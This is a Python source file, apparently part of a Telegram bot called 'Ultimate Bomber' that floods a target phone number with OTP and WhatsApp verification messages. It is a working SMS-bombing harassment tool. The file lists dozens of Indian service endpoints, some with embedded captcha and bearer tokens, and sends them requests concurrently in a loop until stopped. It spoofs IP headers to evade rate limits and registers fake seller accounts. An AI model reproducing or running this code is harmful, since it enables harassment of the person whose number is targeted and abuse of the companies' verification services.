    E.append({"name":"NoBroker_v3","method":"POST","url":"https://www.nobroker.in/api/v3/account/otp/send","headers":{"Content-Type":"application/x-www-form-urlencoded","User-Agent":UA_D},"data":"phone={t}&countryCode=IN"})
    E.append({"name":"ShipRocket_v1","method":"POST","url":"https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send","headers":{"Content-Type":"application/json","User-Agent":UA_D},"data":'{"mobileNumber":"{t}"}'})
    E.append({"name":"PenPencil_OTP","method":"POST","url":"https://api.penpencil.co/v1/users/resend-otp?smsType=1","headers":{"Content-Type":"application/json","User-Agent":UA_D},"data":'{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{t}"}'})
    E.append({"name":"Servetel_OTP","method":"POST","url":"https://api.servetel.in/v1/auth/otp","headers":{"Content-Type":"application/x-www-form-urlencoded","User-Agent":UA_D},"data":"mobile_number={t}"})
    E.append({"name":"Doubtnut_v4","method":"POST","url":"https://api.doubtnut.com/v4/student/login","headers":{"Content-Type":"application/json","User-Agent":UA_D},"data":'{"phone_number":"{t}","language":"en"}'})
    E.append({"name":"GoPinkCabs","method":"POST","url":"https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php","headers":{"Content-Type":"application/x-www-form-urlencoded","User-Agent":UA_D},"data":"check_mobile_number=1&contact={t}"})
    E.append({"name":"Flipkart_2Rome","method":"POST","url":"https://2.rome.api.flipkart.com/api/4/user/otp/generate","headers":{"Content-Type":"application/json","User-Agent":UA_D},"data":'{"mobileNumber":"{t}"}'})

    # ---- NEW WHATSAPP APIS ----
    E.append({"name":"Printe_WA","method":"POST","url":"https://printe-evqm.vercel.app/api/whatsapp/send_otp","headers":{"Content-Type":"application/json","Origin":"https://www.printe.in","Referer":"https://www.printe.in/","User-Agent":UA_D,"Accept":"application/json, text/plain, */*"},"data":'{"phoneNumber":"91{t}"}'})
    E.append({"name":"Khodi_WA","method":"POST","url":"https://mart.khodi.in/api/v1/auth/register/seller","headers":{"Content-Type":"application/json","Origin":"https://mart.khodi.in","Referer":"https://mart.khodi.in/register/seller","User-Agent":UA_D,"Accept":"*/*"},"data":'{"full_name":"Bomber","email":"{email}","phone":"{t}","password":"Password@123","city":"surat","marketplaces":[]}'})
    E.append({"name":"Ravvle_WA","method":"POST","url":"https://api.ravvle.in/auth/phone/send-otp","headers":{"Content-Type":"application/json","Origin":"https://ravvle.in","Referer":"https://ravvle.in/","User-Agent":UA_D,"Accept":"application/json, text/plain, */*"},"data":'{"phone":"+91{t}"}'})

    # ---- NEW APIS from someapi.txt ----
    E.append({"name":"Chaupal","method":"POST","url":"https://chaupalapi.revlet.net/service/api/auth/get/otp","headers":{"Content-Type":"application/json","box-id":"fde76e6a-32a3-8777-122a-f15270e0fd96","session-id":"70e7e6c5-0017-4a93-aa06-6e4790f1b790","tenant-code":"chaupal","Origin":"https://www.chaupal.com","Referer":"https://www.chaupal.com/","User-Agent":UA_D},"data":'{"context":"login","mobile":"91{t}"}'})
    E.append({"name":"Aha","method":"POST","url":"https://api.aha.video/user/v2/signIn/validate/","headers":{"Content-Type":"application/x-www-form-urlencoded","x-myplex-tenant-id":"0461396a-f05d-46e8-b2a7-95906f1cfbbb","contentlanguage":"telugu","clientkey":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJjbGllbnRLZXkiOiJlN2RmZDJlYTNhYjk4YzMyZGVkZmVjY2NjMThhZWQwZjhmYTU3NDBhYzBiN2NiYTA4NDYwZTAwMWZmM2I1YTQzIiwiZGV2aWNlSWQiOiIzY2RjOGE5Yy1hMDM2LTVjMzgtOGI4YS03OTJiMmVhMWFiOGQiLCJ1c2VySWQiOm51bGwsInRlbmFudElkIjoiMDQ2MTM5NmEtZjA1ZC00NmU4LWIyYTctOTU5MDZmMWNmYmJiIiwiaWF0IjoxNzk2Mjg0OTA0LCJleHAiOjE4MTE4MzY5MDR9.wlCly2hhZGc6O1Q_puUUIngEFI5OCEIuhDb5qqcwi84","x-myplex-platform":"pwa","Origin":"https://www.aha.video","Referer":"https://www.aha.video/","User-Agent":UA_D},"data":"userid={t}&country_selector=91"})
    E.append({"name":"Hoichoi","method":"POST","url":"https://prod-api.hoichoi.dev/core/api/v1/auth/signinup/code?language=english&deviceId=b1dff6f82f7664159c22c85e2905ec16","headers":{"Content-Type":"application/json","x-turnstile-token":"1.A16bXi8jrmvbWQbwoLc8NqECrbQIO-GhiP6Q3164iYBnGTjvdnx9GPhu8H54rnaEc1ZI-MRP--dyppf3eqd6TFxmclOeJhizk-KbFT-qoVXRAzMQDMG8rklUCci_TEt-OYwz1lEEN1A348qqyjxyKbyZFp6taeG32dDDFr5QPirF0FX4vxwVghBJjbxcpM0cYrhBjF8IMu16GddKAsPrDi91LA1TT3EOa8dVpTcRiLQKgc9-oa320DWXLW-3CDcbyqCeB0p_JukjKtBazT1Haioa0TP8l3lDRx-FIlgnvcjF-VgfIAjY1hgovMczlKfjndWeSXsPxrttr3L1RQZVgRTy0f-gKDiVxvJTsjIPMc0co8Gp-zsr03BFWWpQBweWRalYw5HO_Mgbdzh6rMDJ2A0WVSA_LUQ_76as_TEM0YxFUhTNqyyz-jyYjEEQ5d98COaAij_C5N-4JrmVs5G1dLJDPVXM4Imgl0vUdynPsB6GpxUTALFV2r6hXGQaI-oip2_rFvEG-4hlnHIngcIcBeL5J4RccOj6KzKlOOxDdRxE4pjYc3v4PLMP5o0GVBfavqRD2wkx8Y6F-Srqk9kiTPkABjXVp6-EUHb4sdk1vp99BFnVvQ9w1d7Y9edG4t2Zx6leZdb7n0Xdpl5XwIfirlk-By-3FHbMgeqLj2ZTgmuLIsR8weal-amCeWPqWXJ2OKorrCvtg_nRjQEctZB8GEGwchSH3Wh0RLy0sZfP7c8ayg-KFCc13UchSmu_c4Lk.eSHW10aJvuLz3cKcT-lR1Q.7566853eae6df451c146b416baba569c5a056bbc1621c5289c1eda1d07022d21","Origin":"https://hoichoi.tv","Referer":"https://hoichoi.tv/","User-Agent":UA_D},"data":'{"phoneNumber":"+91{t}","platform":"WEB"}'})
    E.append({"name":"Pratilipi","method":"POST","url":"https://english.pratilipi.com/graphql","headers":{"Content-Type":"application/json","language":"ENGLISH","access-token":"b1ae1aa3-d73c-491b-bc98-fe7d286435fd","apollographql-client-version":"1.0.0","bucket-id":"89","apollographql-client-name":"WEB_prod","Origin":"https://english.pratilipi.com","Referer":"https://english.pratilipi.com/login","User-Agent":UA_D},"data":'{"operationName":"SendPhoneLoginOTP","variables":{"phone":"+91{t}"},"query":"mutation SendPhoneLoginOTP($phone: String!) { sendPhoneLoginOTP(input: {phone: $phone}) { ... on SendPhoneLoginOTPSuccess { isOTPSent backOffPeriod __typename } ... on SendPhoneLoginOTPError { errorCode errorMessage backOffTime __typename } __typename } }"}'})
    E.append({"name":"Testbook","method":"POST","url":"https://api.testbook.com/api/v2/mobile/signup?mobile={t}","headers":{"Content-Type":"application/json","Origin":"https://testbook.com","Referer":"https://testbook.com/","User-Agent":UA_D},"data":'{"firstVisitSource":{"type":"organic","utm_source":"google","utm_medium":"organic","timestamp":"2026-12-03T08:12:45.000Z","entrance":"https://testbook.com/","referralUrl":"https://www.google.com/"},"signupSource":{"type":"organic","utm_source":"google","utm_medium":"organic","timestamp":"2026-12-03T08:12:45.000Z","entrance":"https://testbook.com/","referralUrl":"https://www.google.com/"},"mobile":"{t}","signupDetails":{"page":"HomePage","pagePath":"/","pageType":"HomePage"}}'})
    E.append({"name":"Adda247","method":"POST","url":"https://userapi.adda247.com/new-phone-verify?src=mweb","headers":{"Content-Type":"application/json","x-auth-token":"fpoa43edty5","cp-origin":"12","Origin":"https://www.adda247.com","Referer":"https://www.adda247.com/","User-Agent":UA_D},"data":'{"phone":"{t}"}'})
    E.append({"name":"ShemarooMe","method":"POST","url":"https://www.shemaroome.com/users/mobile_no_signup","headers":{"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8","X-Requested-With":"XMLHttpRequest","Origin":"https://www.shemaroome.com","Referer":"https://www.shemaroome.com/users/sign_in","User-Agent":UA_D},"data":"mobile_no=%2B91{t}&registration_source=organic"})
    E.append({"name":"UltraJhakaas","method":"POST","url":"https://vsms.mobiotics.com/prodv3/subscriber/v2/subscriber","headers":{"Content-Type":"application/json","Authorization":"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkZXZpY2VpZCI6IjU2MDYwMTI3OTkxMDI1MzQiLCJkZXZpY2V0eXBlIjoiUEMiLCJkZXZpY2VvcyI6IldJTkRPV1MiLCJwcm92aWRlcmlkIjoidWx0cmFoaW4iLCJ0aW1lc3RhbXAiOjE3OTYyODYwMjgsImFwcHZlcnNpb24iOiI0Ni40LjAiLCJpcCI6IjMuMTcyLjgxLjcyIiwiR2VvTG9jSXAiOiIxLjM4LjE0OC4xMjEiLCJ2aXNpdGluZ2NvdW50cnkiOiJJTiIsImlzc3VlciI6InVsdHJhaGluIiwiZXhwaXJlc0luIjo3MjAwLCJwcm92aWRlcm5hbWUiOiJVbHRyYSBWaWRlbyIsImlhdCI6MTc5NjI4NjAzMCwiZXhwIjoxNzk2MjkzMjMwLCJpc3MiOiJ1bHRyYWhpbiJ9.H18rTovELXOR_1SK2Eov3Xl6autdkaA8_vG6T0PMgqE","Origin":"https://www.ultravideo.in","Referer":"https://www.ultravideo.in/","User-Agent":UA_D},"data":'{"devicetype":"PC","deviceos":"WINDOWS","mobileno":"+91{t}","country":"IN"}'})
    E.append({"name":"Atrangii","method":"POST","url":"https://gway.atrangii.in/r/api/v1/otp/send/new/c/countryCode/cdiOpn?familySafe=no","headers":{"Content-Type":"application/json","Origin":"https://atrangii.in","Referer":"https://atrangii.in/","User-Agent":UA_D},"data":'{"mobileNumber":"{t}","countryCode":"+91","response":"0cAFcWeA6qeHQEP32fjUH_oMD6alslFT1pnjozEm5jmdfTFfoalkrS7YUvxSFzaja0waUCf127881opjHPwoGRCwlUK-Li6LjcD-aElz1ga5kKt8Udl002eD0-VmYRUxACjSvW0yLBISkvfC9Wrqff-lzfBjZ-i1NEo5soIgth9msCivnfzAHm2iZ3nbiy4cW8kPt8zXgOiux8lNU6OOQl7f35H79AT_zTYEPZwtWMlP4tryf1NC-bcODRv8yRL3X8or3NAKSNYy77B6_Of0_uEiATbmqzz-XA1WF-TEuD9IYPUvM6uTGaHltltdq0q-Id6cpnzKHHNxrSORAnb4w00sJhqrX9Cu4Aq1Qi_oy3rMtH35zOT5dnpteKSYoPUQNuIJtX2c4uG7HD3vlyllpY_JYzF6_IRwDDoL6AwVxk3p88SwVHlj5_SSJIXlIbis0xK_GI8B7ZzIertGPyZWnvEUwXHsgaKcSwpTV6267jocvLBeiCVebvmlgOqmNUtaEhUtnYHzuceUC7CWK5ve-EqaTyu6bsKr7c2je0slztGuWlfaA-9P47sy8nCrEdsFZJJC5g5Hg8EBlM9V7qcgj-eObNCkm168Ju6xDPwuGArMd7kVkTOqtsG5I8rZZ53ZQk9v7yzgIiDGMsgjsrC73yJIJRb4cx85jzGdN08AEAS5brhdQ4ocYQd2vcWWGMOdPoiuvB9EzWMDP12owZk4oFZeDLmMZI8ezwQaNhLOvxMN0HZYC_HuLbzk3COzFIznz7fJbdnC8Ioy9Nmkg1huzXg104pLW2y1z73MSY_15JJxkDvyvnmxcpoCvz1fZC1bDgK2tCLTRyYE6nWMyFNXZxDB_HV5a19c8Vb4_-QwMAsj12Ce5cf1E7fGIypQQ4E8JGHnW_OfvHm6ZwUCxmvShWv473tkAHxn_mCz-bPfzEJI7dte55Bbn78PfeYMqR3dhHlVr0gzQEKZ2h0EqBnafDZZBru4DCPkryD9AbG4V0XqqEq_8jmdUkEAA7mVxWKdjgoZ4ajmiSR3e0J_v1shbAWeWe85_UYtsicb2EKcM0b8AnXIDVN2yhRHRvhUgjXcvlZR7omlSpjXOwsZQ_tCFxx4Invux-7dYz7fuyTtelLdTMUkoiEOO8glNZhRPJoOLVPaYzzxs8YBLLlZgid55AafL0r-l5CRqC0lWds36VdL-akJYnWzwCftPtU3V4Ov3eAM-cm4R3qiGtHfspWjafz-9IQFYYMgdjPwrlQJAnWgM7g9duVgmnCj_Vcita3OQGcRBoG3Fj1MOI4n7SyFZYlbbKZhUkysbKjlgnaOT6TFARWsXg2YEa2QQpH5Yyg5xb7e4HKGiCJ2eAxTr_IiwDG5JN-6Imiz9zIvPwuba5ZvKcAnPH99FN2ldJPgG4cH0BxeczaIjTLKvjqzW8JmkuYmYm-5a9QLMyNSjIbyE5qgnectX48wAsKZy4FpRhiw8fmxVle5SYAb_6gcaIFWxDmtBBucq3JzRJYMwFoNRq23LmVdtwMyaNNdVOjUNY2Hzc6KPwEtOhFapMJess3NI4qk7VmfICMJ6YmflYYCMhfgBs4ROll-aIeSSYBx8rmDPWbfgLWRg5dH3kbh13DbK8-V1aTS1qksHEanCQSvd8X5lojEoELrDHV0fMfcq-NCrq7QCo4FUjzDxj97Y5VnIaiPTEEqZPXiHpfgJj-7kXJvHILzyZyrPZ4stV4ttG2NZ2VfzOavbdhMvCrO-UeSdZ8NCGTVPkTPCx5Oohs6j3AYqqeFLfYoTTRNIwU-oQ7gNBE03J0yz88Nl9Pj3Hir3jZdncn0WHiYy97wEPpDQM1YAc1ddcqInyIgbHGrb3cF78lJPJBV7hNjA4jhGcbUOB3BkCUJxHhst3tho_lSCEZ01u1XPg_pHtk_e0XrCDuYtTsK-b9BU5JxZVWEGVev9Gy99t1V7R1FnDNkW5tGoo4JK8ukWc_SiE6F7mDTz-c7eNQxkk9NltJgF7k0xtZbPmppITwJ8H1F0XfKyIE0YKt9ysJP9fV1r6IuXUFcgDokJuTBKXzW5vW8iZq-jVBffdXydeZr-MxYbIaGhovX14NGe_5RzMr0ScfvgrmRgJHPWsPO8_viv5tBJDSCjFUtWXuQIpxFYy1UFrddcvbKMj91jVGAiXxeZKGj73tcb-TlykgZ3cGeDH7WhmN4GwGXfFGvlwGuJxtrhpNkRPrOBiUjQ2FPgprsHShJZlldHmH1rEnp67FvwWV_N3S1-J38Yqp8fAOZq-qRl0ICN6aW6w8H8UtFPEhAjc5Pxbjk3uwjn89HZOPpjziY6a58JVLLz2xHq4fKHuKx-hXeuUVIJFiqRrrLwKPT4ojHjaRroIev4mjfm1EhZn5g-quLLl8SKpZpYfa9U8c18KS1q6beo3RhcV8fBLtrerxqghQ37S0EcOsCi7XLcfEx75niHlWiuvclp-aSQHPRVOC1l2-V7k6lrrkTSxk6JHu1a6j7mpW1Sq7nMQdwmtJ7i1e_mLBzTzhd-bXUDCfwyhwbQ_AgUQA4Tutr-NSDEKHoVGSeLJ2YriYNlKN4P8QL6EOIElxlYB32JlZe745w1Vo0zwl9QxKCXCw8zqnmQ_sEZE7bSitTTwz5A27GajcBzUs340Fub7mkXcaUZAU3Bi4M7RLEFDv32ymiebFuPykVCEjIswg_GIOU9rM9Ojzch7nsuSJQ3PQC6Qz1ofJwAJ9xcxMgVG-v09HfwOcmAlDKutnGFO1B0RJu4ddIHQwNhYoMmoGN_iFr9EkVxXhyuXSFa6UpvPJDtrwytiw6C3O6t7rh7THFEcxXJujS4PYVbj"}'})
    E.append({"name":"Dukaan","method":"GET","url":"https://api.mydukaan.io/api/v2/seller/account/seller/sign-in/?mobile={t}&country_code=%2B91","headers":{"Origin":"https://web.mydukaan.io","Referer":"https://web.mydukaan.io/","User-Agent":UA_D,"x-mode":"web"},"data":None})

    return E


ENDPOINTS = build_endpoints()
TOTAL_APIS = len(ENDPOINTS) + len(CURL_APIS)


# ================== HTTP SESSION ==================
async def get_http_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        connector = aiohttp.TCPConnector(limit=200, limit_per_host=50, ssl=False)
        timeout = aiohttp.ClientTimeout(total=REQUEST_TIMEOUT)
        _http_session = aiohttp.ClientSession(connector=connector, timeout=timeout)
    return _http_session


async def fire_endpoint(ep: dict, target: str) -> bool:
    url = ep["url"].replace("{t}", target)
    ts = str(int(time.time() * 1000))
    u_id = uuid.uuid4().hex
    url = url.replace("{timestamp}", ts).replace("{uuid}", u_id)

    spoof = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    headers = {k: v.replace("{t}", target).replace("{timestamp}", ts).replace("{uuid}", u_id) for k, v in ep["headers"].items()}
    headers["X-Forwarded-For"] = spoof
    headers["Client-IP"] = spoof
    headers["X-Request-Id"] = uuid.uuid4().hex

    data = ep["data"]
    if isinstance(data, str):
        data = data.replace("{t}", target).replace("{timestamp}", ts).replace("{uuid}", u_id)
        data = data.replace("{email}", f"bomber{uuid.uuid4().hex[:8]}@gmail.com")

    if ep.get("hmac"):
        secret = bytes.fromhex("4174697368204167726177616c20436f756e7472792044656c69676874")
        msg = f"{ts}|{target}|SMS".encode('utf-8')
        sig = base64.b64encode(hmac.new(secret, msg, hashlib.sha256).digest()).decode('utf-8')
        headers["X-Timestamp"] = ts
        headers["X-Signature"] = sig

    if ep.get("special_sig"):
        random_bytes = os.urandom(32)
        sig = base64.b64encode(random_bytes).decode('utf-8')
        headers["x-timestamp"] = ts
        headers["x-signature"] = sig

    try:
        session = await get_http_session()
        async with session.request(method=ep["method"], url=url, headers=headers, data=data if data else None, ssl=False) as resp:
            await resp.read()
            return resp.status in (200, 201, 202)
    except Exception:
        return False


async def _fire_batch(batch, target):
    tasks = [fire_endpoint(ep, target) for ep in batch]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    return sum(1 for r in results if r is True)


async def _fire_curl(fn, target):
    async with _curl_sem:
        try:
            return await asyncio.to_thread(fn, target)
        except Exception:
            return False


async def _fire_curl_batch(target):
    tasks = [_fire_curl(fn, target) for _, fn in CURL_APIS]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    return sum(1 for r in results if r is True)


# ================== UI HELPERS ==================
def build_status_text(s):
    elapsed = int(time.time() - s["started_at"])
    return (
        "💥 **ULTIMATE BOMBER RUNNING** 💥\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🎯 Target: `{s['target']}`\n"
        f"📡 Total APIs: `{TOTAL_APIS}`\n"
        f"📨 OTPs Sent: `{s['sent']}`\n"
        f"🔄 Round: `{s['round']}`\n"
        f"⏱ Elapsed: `{elapsed}s`\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"`{progress_bar(min(100, (s['round'] % 20) * 5))}`\n"
        "⚡ Status: **MAXIMUM SPEED**\n"
        "🛑 Tap below to stop."
    )


async def status_updater(uid, msg_id, s, bot):
    while s.get("running"):
        await asyncio.sleep(5)
        if not s.get("running"):
            break
        try:
            await bot.edit_message_text(
                chat_id=uid,
                message_id=msg_id,
                text=build_status_text(s),
                parse_mode="Markdown",
                reply_markup=stop_keyboard(),
            )
        except Exception:
            pass


# ================== ERROR HANDLER ==================
async def on_error(update: object, ctx: ContextTypes.DEFAULT_TYPE):
    if isinstance(ctx.error, telegram.error.Conflict):
        logger.warning("⚠️ getUpdates Conflict — another instance is polling same token. Retrying in 10s...")
        await asyncio.sleep(10)
        return
    if isinstance(ctx.error, telegram.error.RetryAfter):
        logger.warning(f"⏳ Flood control: retrying after {ctx.error.retry_after}s")
        await asyncio.sleep(ctx.error.retry_after)
        return
    if isinstance(ctx.error, telegram.error.NetworkError):
        logger.warning(f"🌐 Network error: {ctx.error}. Retrying in 5s...")
        await asyncio.sleep(5)
        return
    logger.exception("❌ Unhandled exception:", exc_info=ctx.error)


# ================== HANDLERS ==================
async def start_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user:
        return
    uid = update.effective_user.id
    if not await is_member(ctx.bot, uid):
        await update.message.reply_text(
            "🔒 **ACCESS LOCKED** 🔒\n\n"
            "You must join our channel to use this bot.\n\n"
            "1️⃣ Click **📢 Join Channel**\n"
            "2️⃣ Come back and click **✅ Verify Membership**",
            reply_markup=force_join_keyboard(),
            parse_mode="Markdown",
        )
        return

    keyboard = [[InlineKeyboardButton("🚀 START ULTIMATE BOMBER 🚀", callback_data="start_bomb")]]
    await update.message.reply_text(
        "💥 **ULTIMATE BOMBER** 💥\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"📡 APIs Loaded: `{TOTAL_APIS}`\n"
        f"⚡ Speed: **MAXIMUM**\n"
        f"🔁 Mode: **Until Stopped**\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "Click below to begin.",
        reply_markup=InlineKeyboardMarkup(keyboard),
        parse_mode="Markdown",
    )


async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not query or not query.from_user:
        return
    uid = query.from_user.id

    if query.data == "verify_join":
        if await is_member(ctx.bot, uid):
            await query.answer("✅ Verified!", show_alert=True)
            keyboard = [[InlineKeyboardButton("🚀 START ULTIMATE BOMBER 🚀", callback_data="start_bomb")]]
            await query.message.edit_text(
                "✅ **MEMBERSHIP VERIFIED** ✅\n\n"
                "Click below to begin.",
                reply_markup=InlineKeyboardMarkup(keyboard),
                parse_mode="Markdown",
            )
        else:
            await query.answer("❌ You haven't joined yet!", show_alert=True)
            await query.message.edit_text(
                "❌ **NOT JOINED YET** ❌\n\n"
                "Join the channel first, then verify again.",
                reply_markup=force_join_keyboard(),
                parse_mode="Markdown",
            )
        return

    await query.answer()

    if query.data == "start_bomb" or query.data == "new_target":
        if not await is_member(ctx.bot, uid):
            await query.message.edit_text(
                "🔒 **JOIN REQUIRED** 🔒\n\nJoin the channel first.",
                reply_markup=force_join_keyboard(),
                parse_mode="Markdown",
            )
            return

        user_sessions[uid] = {"state": "awaiting_target", "running": False}
        await query.message.edit_text(
            "📱 **ENTER TARGET**\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Send a 10-digit number (no +91).\n"
            "Example: `9876543210`",
            parse_mode="Markdown",
        )

    elif query.data == "bomb_again":
        s = user_sessions.get(uid)
        if not s or not s.get("target"):
            await query.message.edit_text(
                "📱 **ENTER TARGET**\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "Send a 10-digit number (no +91).\n"
                "Example: `9876543210`",
                parse_mode="Markdown",
            )
            user_sessions[uid] = {"state": "awaiting_target", "running": False}
            return

        target = s["target"]
        new_s = {
            "target": target,
            "state": "running",
            "running": True,
            "cancelled": False,
            "sent": 0,
            "round": 0,
            "started_at": time.time(),
        }
        user_sessions[uid] = new_s

        msg = await query.message.edit_text(
            "💥 **BOMBER RESTARTED** 💥\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🎯 Target: `{target}`\n"
            f"📡 APIs: `{TOTAL_APIS}`\n"
            "⚡ Speed: **MAXIMUM**\n"
            "🔥 **RUNNING...**",
            reply_markup=stop_keyboard(),
            parse_mode="Markdown",
        )
        new_s["msg_id"] = msg.message_id
        task = asyncio.create_task(run_bombing(uid, new_s, ctx.bot))
        _running_tasks.add(task)
        task.add_done_callback(_running_tasks.discard)

    elif query.data == "stop_bomb":
        s = user_sessions.get(uid)
        if s and s.get("running"):
            s["running"] = False
            s["cancelled"] = True
            await query.message.edit_text(
                "🛑 **STOPPING...**\n\n"
                f"🎯 Target: `{s['target']}`\n"
                f"📨 Sent so far: `{s['sent']}`",
                parse_mode="Markdown",
            )


async def text_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user:
        return
    uid = update.effective_user.id

    if not await is_member(ctx.bot, uid):
        await update.message.reply_text(
            "🔒 Please join the channel first.",
            reply_markup=force_join_keyboard(),
        )
        return

    text = update.message.text.strip()
    s = user_sessions.get(uid)

    if not s or s.get("state") != "awaiting_target":
        return

    if not is_valid_target(text):
        await update.message.reply_text(
            "❌ **INVALID TARGET**\n\n"
            "Send a 10-digit number starting with 6/7/8/9.",
            parse_mode="Markdown",
        )
        return

    s.update(
        target=text,
        state="running",
        running=True,
        cancelled=False,
        sent=0,
        round=0,
        started_at=time.time(),
    )

    msg = await update.message.reply_text(
        "💥 **BOMBER ACTIVATED** 💥\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🎯 Target: `{text}`\n"
        f"📡 APIs: `{TOTAL_APIS}`\n"
        "⚡ Speed: **MAXIMUM**\n"
        "🔥 **STARTING...**",
        reply_markup=stop_keyboard(),
        parse_mode="Markdown",
    )
    s["msg_id"] = msg.message_id

    task = asyncio.create_task(run_bombing(uid, s, ctx.bot))
    _running_tasks.add(task)
    task.add_done_callback(_running_tasks.discard)


async def run_bombing(uid: int, s: dict, bot: Bot):
    target = s["target"]
    sent = 0
    start = time.time()
    idx = 0

    updater = asyncio.create_task(status_updater(uid, s["msg_id"], s, bot))

    try:
        while s.get("running"):
            s["round"] += 1

            batch = []
            for _ in range(CONCURRENCY):
                batch.append(ENDPOINTS[idx % len(ENDPOINTS)])
                idx += 1

            ok_aio = await _fire_batch(batch, target)
            ok_curl = await _fire_curl_batch(target)

            sent += ok_aio + ok_curl
            s["sent"] = sent

            if DELAY > 0:
                await asyncio.sleep(DELAY)

    except asyncio.CancelledError:
        logger.info(f"Bombing task cancelled for user {uid}")
        s["running"] = False
        s["cancelled"] = True
        raise
    except Exception as e:
        logger.exception(f"Bombing error: {e}")
    finally:
        s["running"] = False
        with contextlib.suppress(asyncio.CancelledError):
            updater.cancel()
            with contextlib.suppress(Exception):
                await updater

        elapsed = int(time.time() - start)
        try:
            if s.get("cancelled"):
                text = (
                    "🛑 **BOMBING STOPPED** 🛑\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    f"🎯 Target: `{target}`\n"
                    f"📨 Total OTPs: `{sent}`\n"
                    f"⏱ Time: `{elapsed}s`\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Stopped by user.\n\n"
                    "🔁 Press **BOMB AGAIN** to restart."
                )
            else:
                text = (
                    "✅ **BOMBING COMPLETED** ✅\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    f"🎯 Target: `{target}`\n"
                    f"📨 Total OTPs: `{sent}`\n"
                    f"⏱ Time: `{elapsed}s`\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Loop ended.\n\n"
                    "🔁 Press **BOMB AGAIN** to restart."
                )
            await bot.edit_message_text(
                chat_id=uid,
                message_id=s["msg_id"],
                text=text,
                parse_mode="Markdown",
                reply_markup=again_keyboard(),
            )
        except Exception:
            pass


# ================== LIFECYCLE HOOKS ==================
async def _post_init(app: Application):
    """Runs once when the bot starts — initializes global resources."""
    global _curl_sem
    _curl_sem = asyncio.Semaphore(CURL_CONCURRENCY)
    logger.info("✅ Premium Bomber starting...")
    logger.info(f"📡 Total APIs: {TOTAL_APIS}")


async def _post_shutdown(app: Application):
    """Runs once when the bot is shutting down — cleans up everything."""
    global _http_session, _curl_sem

    logger.info("🧹 Shutting down: cleaning up tasks and sessions...")

    # 1. Tell all users to stop and cancel running tasks
    for s in user_sessions.values():
        s["running"] = False
        s["cancelled"] = True

    tasks = list(_running_tasks)
    for t in tasks:
        t.cancel()

    if tasks:
        # Give them time to finish the finally block (send goodbye messages)
        await asyncio.gather(*tasks, return_exceptions=True)
    _running_tasks.clear()

    # 2. Close the shared aiohttp session
    if _http_session is not None and not _http_session.closed:
        try:
            await _http_session.close()
        except Exception as e:
            logger.warning(f"Error closing http session: {e}")
        _http_session = None

    _curl_sem = None
    logger.info("✅ Cleanup complete.")


# ================== DUMMY HEALTH SERVER ==================
async def start_health_server():
    """Render free tier ko alive rakhne ke liye dummy HTTP server."""
    from aiohttp import web

    async def health(request):
        return web.Response(text="ok")

    app = web.Application()
    app.router.add_get("/", health)
    app.router.add_get("/health", health)

    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.environ.get("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    logger.info(f"🌐 Health server listening on port {port}")


# ================== MAIN ==================
def main():
    if not BOT_TOKEN:
        sys.exit("❌ BOT_TOKEN missing from .env file")

    async def _run():
        await start_health_server()

        app = (
            Application.builder()
            .token(BOT_TOKEN)
            .post_init(_post_init)
            .post_shutdown(_post_shutdown)
            .build()
        )

        app.add_handler(CommandHandler("start", start_cmd))
        app.add_handler(CallbackQueryHandler(button_handler))
        app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
        app.add_error_handler(on_error)

        await app.initialize()
        await app.start()
        await app.updater.start_polling(
            allowed_updates=Update.ALL_TYPES,
            drop_pending_updates=True,
            poll_interval=1.0,
            timeout=30,
        )
        logger.info("✅ Bot polling started")
        await asyncio.Event().wait()

    try:
        asyncio.run(_run())
    except (KeyboardInterrupt, SystemExit):
        logger.info("🛑 Shutdown requested")


if __name__ == "__main__":
    main()
